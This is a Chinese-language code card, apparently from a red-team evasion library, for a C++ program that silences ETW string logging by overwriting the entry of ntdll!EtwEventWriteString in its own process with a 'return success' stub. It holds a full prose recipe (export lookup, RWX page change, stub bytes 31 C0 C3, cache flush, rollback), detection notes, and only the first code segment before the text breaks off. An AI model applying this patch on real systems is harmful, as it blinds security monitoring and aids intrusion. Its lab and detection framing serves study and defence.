# ETW EtwEventWriteString 补丁（R-C2X-195）

语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；在当前进程地址空间运行，无需跨进程权限；`ntdll.dll` 位于 System32、`.text` 页可临时改保护；目标构建存在 `EtwEventWriteString` 导出 ｜ 动作：`GetModuleHandleW(L"ntdll.dll") → GetProcAddress("EtwEventWriteString") → 校验导出地址与入口首 3 字节（对照磁盘 System32 ntdll）→ 保存原首 3 字节 → 注册自备测试 Provider → 调用 EtwEventWriteString 基线 → VirtualProtect(页, PAGE_EXECUTE_READWRITE, &old) → 覆写为 31 C0 C3（xor eax,eax; ret，返回 ERROR_SUCCESS）→ 按 old 还原 → FlushInstructionCache → 补丁后与恢复后各触发一次 → 自动/异常回滚原字节` ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<PATCH_BYTES>`、`<TEST_STRING>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-195 的完整可编译 C++17 单文件实现，源文件保存为 `EtwEventWriteString补丁.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `ntdll.dll` 的 `EtwEventWriteString` 导出，保存入口原首 3 字节，把 `.text` 页临时改为 `PAGE_EXECUTE_READWRITE`，写入 `<PATCH_BYTES>` 默认 `31 C0 C3`（`xor eax,eax; ret`，返回 `ERROR_SUCCESS`），按 `old` 还原页保护并刷新指令缓存；随后用自备测试 Provider 句柄按 `EtwEventWriteString(RegHandle, Level, Keyword, String)` 在补丁前、补丁后、恢复后各触发一次，记录返回码，最后自动恢复原首 3 字节。用途是验证 ETW 字符串写入出口 `ntdll!EtwEventWriteString` 被改为“返回成功但不写出”后，哪些 Provider 事件断档、哪些写入路径与旁路遥测仍然正常，以及跨视角 `ntdll` `.text` 完整性比对的观测面。

`ntdll!EtwEventWriteString` 不是 Windows SDK 公开文档单独列出的 API；公开文档列出的是 `advapi32!EventWriteString`（`REGHANDLE, UCHAR Level, ULONGLONG Keyword, PCWSTR String`，适用于事件数据为字符串或未定义清单的 Provider，见库内 [writing-manifest-based-events.md](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/win32/desktop-src/ETW/writing-manifest-based-events.md) 第 23 行）。`ntdll!EtwEventWriteString` 的名称、原型与转发关系来自公开逆向共识与 ntdll 导出表，未在目标 Windows 构建上反汇编核对；`GetProcAddress` 返回非空只证明导出名存在，不证明签名与本卡注释完全一致。本卡只对**当前自有进程**做内存改写，不跨进程注入，不修改磁盘 `ntdll.dll`，不操作系统 ETW 会话、不注入既有进程、不写注册表或服务，不提供针对第三方安全产品的部署步骤，不写真实地址、凭据、密钥或恶意载荷，不提交二进制。补丁与自备 Provider 都只存在于进程退出前，进程退出即消失。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<PATCH_BYTES>`、`<TEST_STRING>` 按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节，写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制与观测依据库内 [ETW 架构与绕过：机制与源码拆解](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/机制与源码拆解.md) 第 3.3–3.4、6.1 节与 [检测映射](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/检测映射.md) 第 2.3、3.2 节，以及同主题已交付卡 [EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）与 [NtTraceEvent 与 EtwEventWriteFull 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32）；以上均为静态阅读与文档核对，本卡**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **函数签名、返回码语义与 3 字节桩**。调用触发路径按公开逆向共识为 `EtwEventWriteString(REGHANDLE RegHandle, UCHAR Level, ULONGLONG Keyword, PCWSTR String)`，返回 `ULONG`（Win32 错误码），成功为 `ERROR_SUCCESS`（`0`）；`advapi32!EventWriteString` 是对应公开 API，通常转发到该 ntdll 导出（转发关系须以目标 Windows 构建反汇编核对）。与 `EventWrite` 一样，**没有任何会话监听或事件被过滤时也返回 `ERROR_SUCCESS`**（见库内 [nf-evntprov-eventwrite.md](../../../../检测响应/终端检测机制深挖/ETW架构与绕过/上游原文/sdk-api/sdk-api-src/content/evntprov/nf-evntprov-eventwrite.md) 的返回码说明），所以入口改为 `31 C0 C3`（`xor eax,eax; ret`）后调用方得到 0，无法区分“事件已写出”“无会话监听”与“被静音”，既不报错也不降级。`33 C0 C3` 是同一条 `xor eax,eax` 的等价编码，写检测签名时应同时覆盖两种；只覆写入口 3 字节的桩与公开资料常见的“patch 前 14 字节”不同，只按 14 字节特征写的规则会漏掉 3 字节桩。x64 Microsoft ABI 由调用方清栈，故用 `C3`（`ret`）而不是 `ret imm16`；x86 构建不适用本卡桩，源码在编译期拒绝非 x64。

2. **解析导出、模块路径与磁盘副本校验**。程序用 `GetModuleHandleW(L"ntdll.dll")` 取已加载模块（不触发新的加载），再用 `GetModuleFileNameW` 与 `GetSystemDirectoryW` 比对，要求实际路径为 System32 下的 `ntdll.dll`，防止加载路径被同名模块替换。`GetProcAddress("EtwEventWriteString")` 返回地址必须落在 `ntdll` 的 `SizeOfImage` 范围内，若导出被设置为转发字符串（forwarder）或地址跳到外部模块则拒绝并退出 3。随后程序读取磁盘 `System32\ntdll.dll` 的 PE 导出表，按名称定位同一导出并取文件中的首 3 字节，与内存入口首 3 字节比较；`VirtualQuery` 确认入口位于 `MEM_COMMIT`、`MEM_IMAGE` 且可执行的页，并记录基线保护（通常为 `PAGE_EXECUTE_READ` 0x20）。磁盘副本解析失败、导出缺失、转发字符串、区域类型或保护不符都归 `E_VERIFY`（退出 3），不写任何内存。

3. **入口首字节校验与“已被 EDR hook”分支**。入口检查有三种结果：① 内存首 3 字节等于 `<PATCH_BYTES>`，视为已处于目标补丁态，记录 `patch.already_patched` 并跳过写入（幂等），不把未知状态覆盖成另一种补丁，也不在本卡内“恢复”它；② 与磁盘副本一致，按正常流程保存原字节并打补丁；③ 与磁盘副本不一致且不等于目标补丁字节，可能是 EDR/安全产品已在该入口安装了跳转、内联钩子，或其他工具改了 prologue。此时若直接覆写前 3 字节，可能只覆盖 `E9 rel32` 或 `FF 25` 绝对跳转的一段，造成指令错位或破坏第三方钩子，因此程序记录 `hook.reject`（同时打印内存与磁盘首 3 字节十六进制）并以 `E_VERIFY` 退出 3，**不写入**。若确实需要观察已 hook 环境，应在隔离快照中先确认入口字节与钩子归属，再决定是否另行处置；本卡不自动绕过或移除他人钩子。`GetProcAddress` 返回地址属于 `ntdll` 也不能证明入口未被通过跳板/IAT 间接挂钩，需结合导出表、调用栈与内存比对综合判断。

4. **导出缺失时回退到 EtwEventWrite 卡**。若目标构建的 `ntdll` 没有 `EtwEventWriteString` 导出，`resolve_export` 返回“export not found”，程序写 `export.absent`（WARN，`rc=1`，短码 `E_NOT_FOUND`）并提示改用 [EtwEventWrite 补丁](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/EtwEventWrite补丁.md)（R-C2X-31）或 [NtTraceEvent 与 EtwEventWriteFull 变体](../../../../检测响应/免杀与终端规避/代码卡/规避/ETW/NtTraceEvent与EtwEventWriteFull.md)（R-C2X-32），以退出码 1 结束，不对 `EtwEventWrite` 等其它导出做隐式替换。若导出存在但地址落在 `ntdll` 映像外、被识别为转发器或入口页不合法，归 `E_VERIFY`（退出 3），与“缺失”分开记录，便于判读失败面。

5. **作用范围与受影响的 Provider**。补丁只改当前进程地址空间内的 `ntdll` 代码页，不是系统全局开关，也不影响其他进程、内核态或磁盘文件。下表按“是否在当前进程内经过 `ntdll!EtwEventWriteString`”划分，具体事件是否命中仍取决于目标 Windows 构建、Provider 实现与会话启用配置，属静态推导，未实机逐条验证。

   | 路径 / Provider | 是否经本进程 `ntdll!EtwEventWriteString` | 本补丁影响与差异 |
   | --- | --- | --- |
   | 使用 `EventWriteString` / 字符串事件的清单或 classic Provider（同进程） | 是（`advapi32!EventWriteString` 或直接 `ntdll!EtwEventWriteString`） | 字符串事件静音且返回 0；`EventEnabled` 与内核启用位仍可能为真；`EventsLost` 不增 |
   | 使用 `EventWrite`、`EventWriteEx`、`TraceLoggingWrite` 的 Provider（经 `EtwEventWrite` / `EtwEventWriteFull` / `EtwEventWriteTransfer`） | 否（不同导出或内部路径） | 补丁 `EtwEventWriteString` **不覆盖**这些写入路径，事件仍可能出现；需按 R-C2X-31、R-C2X-32 分别对照 |
   | 内部自行把字符串事件转发到 `EtwEventWriteString` 的组件 | 视实现而定（须反汇编或调用栈核对） | 若经该导出则断档；若直接走 `EtwEventWriteFull`/`NtTraceEvent` 则不受影响 |
   | 内核 Provider（`Microsoft-Windows-Kernel-Process`、`-Kernel-File`、`-Kernel-Registry` 等） | 否（内核态发射，不经过目标进程 `ntdll`） | 不受影响，进程/线程/文件/注册表类内核事件照常产出 |
   | ETW-TI `Microsoft-Windows-Threat-Intelligence`（`{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`） | 否（内核发射，订阅需 Anti-Malware PPL） | 不受影响；可观察本进程对 `ntdll` 代码页的 `VirtualProtect`/`NtProtectVirtualMemory` 改动 |
   | Sysmon、Security 4688/4624、EventLog 服务、内核回调与 EDR 自有遥测 | 否（由驱动/服务生成，不经被补丁进程的 `ntdll`） | 不受影响，可作为“用户态字符串 ETW 断档”的交叉对照；不能因没有 Sysmon 10 判定无补丁 |
   | .NET `EventSource` 的 `EventPipe` / 进程内 `EventListener` | 否（平行管道） | 不受影响；若某事件在 ETW 缺失但在 EventPipe/监听器仍在，可指向 ETW 出口被干扰 |

6. **触发路径与自备 Provider 的判读**。程序从 `ntdll` 动态解析 `EtwEventRegister` / `EtwEventUnregister`（公开 API `EventRegister`/`EventUnregister` 的对应转发层），用卡内固定的隔离测试 GUID 注册自备 Provider，得到 `RegHandle` 后调用 `EtwEventWriteString(RegHandle, Level=2, Keyword=0x1, String=<TEST_STRING>)`。调用返回 0 只说明这次调用本身成功；**即使没有会话监听也返回 0**，所以本程序不把“返回 0”当作事件已记录，真实事件是否到达要由外部隔离靶场自建 ETW 会话采集对照：补丁前触发应能在该会话看到一条字符串事件，补丁后触发应看不到，恢复后再触发应再次出现。本卡只记录返回码与阶段日志（`trigger.before`/`trigger.after_patch`/`trigger.after_restore`），不启动、不停止任何 ETW 会话，不写 `.etl`。`Level` 与 `Keyword` 为固定示意值，若外部会话按 Level/Keyword 过滤，应让过滤范围覆盖它们。

7. **写入顺序、保护恢复与自动回滚**。打补丁与恢复原字节共用同一写入函数：`VirtualProtect(入口地址, 3, PAGE_EXECUTE_READWRITE, &old)` → 写入字节 → `_ReadWriteBarrier()` → `VirtualProtect(..., old, &tmp)` 按 `old` 还原——`FlushInstructionCache(GetCurrentProcess(), 入口地址, 3)` 清当前进程指令缓存 → 回读校验字节 → `VirtualQuery` 确认页保护回到 `old`。`VirtualProtect` 按 4 KiB 页粒度改保护，会短暂影响同页相邻函数，轮询页保护可能错过 RWX 窗口。正常路径在补丁后触发、可选保持窗口（`--hold-ms`，0–60000，默认 0）结束后自动写回原首 3 字节并校验；任一后续步骤失败时 `catch` 先尝试恢复原字节、再注销 Provider；若 `apply_patch` 写入后校验失败，也会先按保存的原字节尝试回滚并记 `patch.rollback`。回滚本身也可能失败（例如页被额外保护），此时记 `patch.rollback_failed` 并退出，最终兜底是终止该自有靶场进程——补丁仅存在于进程内存，进程退出即消失；不手工改写系统 DLL。

8. **`--selftest` 只读模式与配置边界**。`--selftest` 只解析并合并四层配置、校验 `<PATCH_BYTES>`（必须恰好 3 字节十六进制，默认 `31 C0 C3`）与 `<TEST_STRING>`（1–256 字节、合法 UTF-8、无控制字符），向 `stdout` 输出将写入的目标导出、桩字节与配置摘要；**不调用 `GetModuleHandleW`/`GetProcAddress`/`VirtualProtect`，不注册 Provider，不触发事件，不修改任何内存**。`<PATCH_BYTES>` 允许配置成其他 3 字节序列用于检测规则对照，但本卡默认与调用链只描述 `31 C0 C3`；若配成会使函数崩溃或返回非 0 的字节，调用方可能异常，属于配置者自担的靶场实验，应在隔离快照内进行。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：D02 已有 `<CONFIG_FILE>`、`<LOG_LEVEL>`，以及按需求行与 D02 命名规则在卡内声明的 `<PATCH_BYTES>`、`<TEST_STRING>`（跨卡复用前应先登记到 D02 第 2 节并同步 D18 术语表）。本卡只改当前进程，不涉及 `<TARGET_PID>` 等未用占位符。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键和尾随内容 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |
| `<PATCH_BYTES>`（本卡新增） | hex string，默认 `31 C0 C3`；可选空格/逗号/冒号分隔，必须解析为恰好 3 字节 | `patch_bytes` | `CSKF_PATCH_BYTES` | `CSKF_PATCH_BYTES_DEFAULT` | `--patch-bytes` | 覆写到入口首 3 字节的桩；默认 `31 C0 C3` 即 `xor eax,eax; ret`，返回 `ERROR_SUCCESS`；其它值仅用于隔离靶场检测对照 |
| `<TEST_STRING>`（本卡新增） | string，默认 `cskf-lab-etw-string`；1–256 字节、合法 UTF-8、不含控制字符（`< 0x20` 或 `0x7F`） | `test_string` | `CSKF_TEST_STRING` | `CSKF_TEST_STRING_DEFAULT` | `--test-string` | 触发 `EtwEventWriteString` 的测试字符串，转为 UTF-16（`PCWSTR`）传入；仅占位示例值 |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只读配置与计划输出，不加载模块、不写内存）、`--hold-ms <ms>`（补丁保持窗口，0–60000，默认 0，用于让外部采集器在补丁态观察事件断档）、`--help`（打印用法退出 0）。合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。错误分类：未知参数、缺值、空值、`log_level` 非枚举、`patch_bytes` 非 3 字节十六进制、`test_string` 超长/非 UTF-8/含控制字符、`--hold-ms` 越界、显式配置不存在退出 1（`E_ARG`）；JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB 退出 3（`E_JSON`）；已知字段类型不是字符串退出 3（`E_VERIFY`）；配置/磁盘 `ntdll` 读取被拒或 `VirtualProtect` 被拒退出 4（`E_PERM`）；其它 I/O 与系统错误、未预期异常退出 2（`E_INTERNAL`）；目标导出缺失按 `E_NOT_FOUND` 退出 1 并提示回退到 R-C2X-31/32。

隔离靶场 `cskf.json` 示例（字段只含本卡用到项，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "log_level": "INFO",
  "patch_bytes": "31 C0 C3",
  "test_string": "cskf-lab-etw-string"
}
```
条件：仅在隔离靶场临时目录使用，测试后删除，不提交入库；`patch_bytes` 必须为 3 字节十六进制，默认 `31 C0 C3`；默认配置不存在时跳过 JSON 层并记 WARN。JSON 块按 RFC 8259 不支持注释与尾随逗号，解释写在本段正文。
检测/噪声：读取配置不产生内存改写、事件触发或网络连接；`config.loaded` 只记日志级别、桩字节、测试字符串长度、保持毫秒数与是否加载 JSON，不打印配置文件原文或完整测试字符串；未知字段只记一次计数告警。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `etwstrpatch`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（写入字节数或测试字符串 UTF-16 字节数）。事件名：`config.default_missing`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`module.loaded`、`export.resolved`、`export.absent`、`query.ok`、`disk.orig`、`mem.orig`、`hook.reject`、`patch.already_patched`、`provider.registered`、`trigger.before`、`patch.protect`（DEBUG）、`patch.applied`、`trigger.after_patch`、`patch.hold`、`patch.restored`、`trigger.after_restore`、`provider.unregistered`、`patch.rollback`、`patch.rollback_failed`。这些是**本程序自产日志**，不是 ETW 会话或系统遥测记录。

一条虚构的成功流程日志示例（时间、RVA、状态码均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"etwstrpatch","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO patch=31 C0 C3 test_string_len=19 hold_ms=0 json_loaded=1 selftest=0"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"etwstrpatch","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"ntdll.dll loaded from System32"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"etwstrpatch","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"EtwEventWriteString resolved rva=0x000A2B10"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"etwstrpatch","event":"disk.orig","session_id":"","task_id":"","rc":0,"msg":"disk ntdll export bytes=48 89 5C rva=0x000A2B10","bytes":3}
{"ts":"2026-12-23T08:00:00.129Z","level":"INFO","component":"etwstrpatch","event":"provider.registered","session_id":"","task_id":"","rc":0,"msg":"lab provider registered","bytes":0}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"etwstrpatch","event":"trigger.before","session_id":"","task_id":"","rc":0,"msg":"EtwEventWriteString before patch returned status=0x00000000","bytes":38}
{"ts":"2026-12-23T08:00:00.132Z","level":"INFO","component":"etwstrpatch","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"stub 31 C0 C3 written, protection restored and cache flushed","bytes":3}
{"ts":"2026-12-23T08:00:00.134Z","level":"INFO","component":"etwstrpatch","event":"trigger.after_patch","session_id":"","task_id":"","rc":0,"msg":"EtwEventWriteString after patch returned status=0x00000000","bytes":38}
{"ts":"2026-12-23T08:00:00.136Z","level":"INFO","component":"etwstrpatch","event":"patch.restored","session_id":"","task_id":"","rc":0,"msg":"original bytes restored and protection back to baseline","bytes":3}
{"ts":"2026-12-23T08:00:00.138Z","level":"INFO","component":"etwstrpatch","event":"trigger.after_restore","session_id":"","task_id":"","rc":0,"msg":"EtwEventWriteString after restore returned status=0x00000000","bytes":38}
```
条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`patch.protect` 为 `DEBUG`，默认 `INFO` 级别不输出。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、RVA、字节与返回状态，不含真实地址、凭据、密钥或完整测试字符串内容；示例中的 `disk.orig` 字节与 RVA 为虚构示意，实际值随 Windows 构建变化。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁写入、触发、保持、恢复与 Provider 注销全部成功；入口已是目标补丁字节时的幂等成功 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值/空值、`log_level` 非枚举、`patch_bytes` 非恰好 3 字节十六进制、`test_string` 为空/超 256 字节/非 UTF-8/含控制字符、`--hold-ms` 越界、显式 `--config`/`CSKF_CONFIG` 不存在（`E_ARG`）；`EtwEventWriteString` 导出缺失并回退到 EtwEventWrite 卡（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | 非权限类 `VirtualQuery`/`VirtualProtect`/`FlushInstructionCache`/磁盘 `ntdll` 读取失败、配置读取的非常见 I/O 失败、`main` 兜底未预期异常；本卡不联网，不产生 `E_NET`/`E_TIMEOUT` |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、空文件、非 UTF-8、重复键、顶层非对象、尾随内容、超 1 MiB（`E_JSON`）；配置字段类型非字符串、非 x64 构建、`ntdll` 不在 System32、导出地址不在 `ntdll` 映像内、磁盘 PE/导出表解析失败或为 forwarder、入口页非 `MEM_IMAGE`/已提交/可执行、入口首字节与磁盘不一致（疑似 hook）或回读/保护校验失败、`EtwEventRegister`/`EtwEventWriteString` 返回非 0、回滚失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置或磁盘 `ntdll` 读取被拒；`VirtualProtect` 改为 RWX 或还原保护返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`（CFG/ACG/第三方产品保护 `ntdll` 页时的预期失败面，未实测） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS EtwEventWriteString补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `EtwEventWriteString补丁.exe`，编译产物不提交；MinGW-w64 语法检查可用 `g++ -std=c++17 -Wall -Wextra -fsyntax-only EtwEventWriteString补丁.cpp`）。

校验：`EtwEventWriteString补丁.exe --selftest`（只读配置与计划输出，期望 `stdout` 最后一行 `selftest ok`、退出码 0；`stderr` 为 D02 JSON Lines，可用 `2>verify.jsonl` 后 `jq -c . verify.jsonl` 校验；非法参数/配置分别退出 1、3、4；本卡未编译运行，未做靶场实测）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// EtwEventWriteString补丁.cpp 第 n/11 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `EtwEventWriteString补丁.cpp`。第 1–2 段为文件头、常量与日志/工具，第 3–6 段为 JSON 解析、命令行、文件读取与四层配置合并，第 7–8 段为 PE 导出解析与页保护/字节写入，第 9–10 段为磁盘原字节、Provider 与补丁触发主流程，第 11 段为只读自检、用法与入口。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向。

### 1. 文件头、编译期默认值、常量与受控异常类型

本段给出 `EtwEventWriteString补丁.cpp` 的编译前提、`<chrono>` 等头文件、x64 编译期约束、四个 D02 编译期默认宏、目标模块/导出名、3 字节桩长度与上限常量，以及自备测试 Provider GUID、ntdll 动态函数原型和 `PatchError` 异常类型。它不执行系统调用，所有默认值仅在命令行、环境变量与 JSON 均未提供时兜底，并由后续段按四层优先级覆盖。

```cpp
// EtwEventWriteString补丁.cpp 第 1/11 段：文件头、编译期默认值、常量与受控异常类型
// EtwEventWriteString补丁.cpp — R-C2X-195：ETW ntdll!EtwEventWriteString 内存补丁（C++17/MSVC x64/仅当前进程）
// 调用链：GetModuleHandleW("ntdll.dll") -> GetProcAddress("EtwEventWriteString") -> 校验入口与磁盘副本
//   -> 保存原首 3 字节 -> 注册自备 Provider -> 调用 EtwEventWriteString 基线 -> VirtualProtect(RWX)
//   -> 写入 <PATCH_BYTES>（默认 31 C0 C3：xor eax,eax; ret，返回 ERROR_SUCCESS）-> 按 old 还原保护
//   -> FlushInstructionCache -> 补丁后与恢复后各触发一次 -> 退出前恢复原字节（异常亦回滚）。
// 选项：--selftest（只读）、--hold-ms <ms>、--config <file>、--log-level <level>、
//       --patch-bytes <hex>、--test-string <text>、--help。
// 配置（D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；stderr JSON Lines；退出码 0–4。
// 安全边界：仅限已授权隔离靶场/自有测试虚拟机/自建测试进程；不跨进程、不改磁盘 ntdll.dll、
//           不提供针对第三方安全产品的部署步骤；示例只使用占位符与隔离值。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00      // Windows 10 及以上 API
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN     // 裁剪 Win32 头文件
#endif
#ifndef NOMINMAX
#define NOMINMAX                // 避免 windows.h 的 min/max 宏与 <algorithm> 冲突
#endif
// windows.h 提供 Win32 API、PE 结构与 GUID；intrin.h 提供写内存屏障；
// 其余标准库提供定宽整数、时间、格式化、异常、字符串与容器。
#include <windows.h>
#include <intrin.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <ctime>
#include <wchar.h>
#include <exception>
#include <string>
#include <utility>
#include <vector>
// x64 专用 3 字节桩：在 x86 上 ret 桩会破坏调用约定栈平衡，编译期直接拒绝。
#if !defined(_M_X64) && !defined(__x86_64__)
#error "EtwEventWriteString补丁.cpp requires x64"
#endif
// 四个 D02 编译期默认宏可在 /D 命令行覆盖；正式运行仍由四层优先级合并。
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_PATCH_BYTES_DEFAULT
#define CSKF_PATCH_BYTES_DEFAULT "31 C0 C3"
#endif
#ifndef CSKF_TEST_STRING_DEFAULT
#define CSKF_TEST_STRING_DEFAULT "cskf-lab-etw-string"
#endif
namespace {
// ---------------- 常量、接口类型与全局状态 ----------------
// 以下常量定义日志组件、目标模块/导出名、桩长度、输入上限与自备测试 Provider GUID。
constexpr const char* kComponent = "etwstrpatch";              // D02 日志 component（固定小写）
constexpr const wchar_t* kNtdllName = L"ntdll.dll";             // 进程启动即映射的系统模块
constexpr const char* kExportName = "EtwEventWriteString";      // 本卡补丁目标：ntdll 导出
// 本卡只覆写入口 3 字节；<PATCH_BYTES> 必须解析为恰好 3 字节，避免破坏后续指令边界。
constexpr size_t kPatchLen = 3;
constexpr uint8_t kDefaultPatch[kPatchLen] = {0x31, 0xC0, 0xC3}; // xor eax,eax; ret（默认）
// 输入上限：配置 1 MiB、路径 260 字符、日志 msg 256 字节、ntdll 映像 64 MiB、测试字符串 256 字节。
constexpr size_t kMaxConfigBytes = 1024u * 1024u;
constexpr size_t kMaxPathChars = 260;
constexpr size_t kMaxMsgBytes = 256;
constexpr size_t kMaxNtdllBytes = 64u * 1024u * 1024u;
constexpr size_t kMaxTestStringBytes = 256;
constexpr DWORD kMaxHoldMs = 60000;   // 补丁保持窗口上限 60 秒，避免长时间留下改写页
constexpr int kMaxJsonDepth = 16;     // JSON 嵌套深度上限，防栈耗尽
// 自备隔离靶场测试 Provider GUID（非真实产品 GUID）；仅用于本进程注册与触发对照。
const GUID kLabProviderGuid = {0x7c1e2d3a, 0x4b5c, 0x4d6e, {0x8f, 0x90, 0x0a, 0x1b, 0x2c, 0x3d, 0x4e, 0x5f}};
// ntdll 导出动态函数原型（公开逆向共识）：返回 ULONG Win32 错误码；无会话监听时也返回 0。
using EtwRegHandle = ULONGLONG;
using PFN_EtwEventRegister = ULONG (NTAPI*)(LPCGUID, PVOID, PVOID, EtwRegHandle*);
using PFN_EtwEventUnregister = ULONG (NTAPI*)(EtwRegHandle);
using PFN_EtwEventWriteString = ULONG (NTAPI*)(EtwRegHandle, UCHAR, ULONGLONG, PCWSTR);
// 日志级别数值与 D02 level 名称一一对应；带前缀常量避免与系统头文件宏潜在冲突。
constexpr int kLogDebug = 0, kLogInfo = 1, kLogWarn = 2, kLogError = 3;
// g_log_level：日志阈值，取值 kLogDebug..kLogError；配置合并后更新。
int g_log_level = kLogInfo;
// PatchError：受控异常，携带 D02 退出码分类 rc（0–4）、错误短码 err 与单行原因 msg。
struct PatchError : std::exception {
    int rc;
    std::string err;
    std::string msg;
    // 构造函数：保存退出码、短码与原因文本；what() 返回原因供兜底日志使用。
    PatchError(int r, const std::string& e, const std::string& m) : rc(r), err(e), msg(m) {}
    // what：返回 msg 的 C 字符串，不抛异常。
    const char* what() const noexcept override { return msg.c_str(); }
};
```

条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可用 `/DCSKF_*_DEFAULT=...` 覆盖默认宏；`PatchError` 只作内存载体，不触发系统动作。
检测/噪声：无独立行为，随主流程（配置合并、补丁与回滚）触发；本段只有声明、宏与类型定义，运行时不产生文件、进程、内存保护或 ETW 事件。

### 2. 日志级别、JSON Lines 输出、十六进制与 UTF-8 工具

本段实现后段共用的纯计算与日志辅助：`level_of` 映射日志阈值，`json_escape` 转义 JSON 字符串内容，`utc_now_ms` 生成 RFC 3339 UTC 毫秒时间戳，`win_err`/`hex_u32`/`bytes_to_hex` 格式化错误码、RVA/保护值与字节，`utf8_valid` 在 JSON 解析前严格校验 UTF-8，`emit_log` 按 D02 第 4 节写 `stderr` JSON Lines，`to_wide_utf8` 与 `env_nonempty` 分别服务 UTF-16 转换和环境变量读取。

```cpp
// EtwEventWriteString补丁.cpp 第 2/11 段：日志级别、JSON Lines 输出、十六进制与 UTF-8 工具
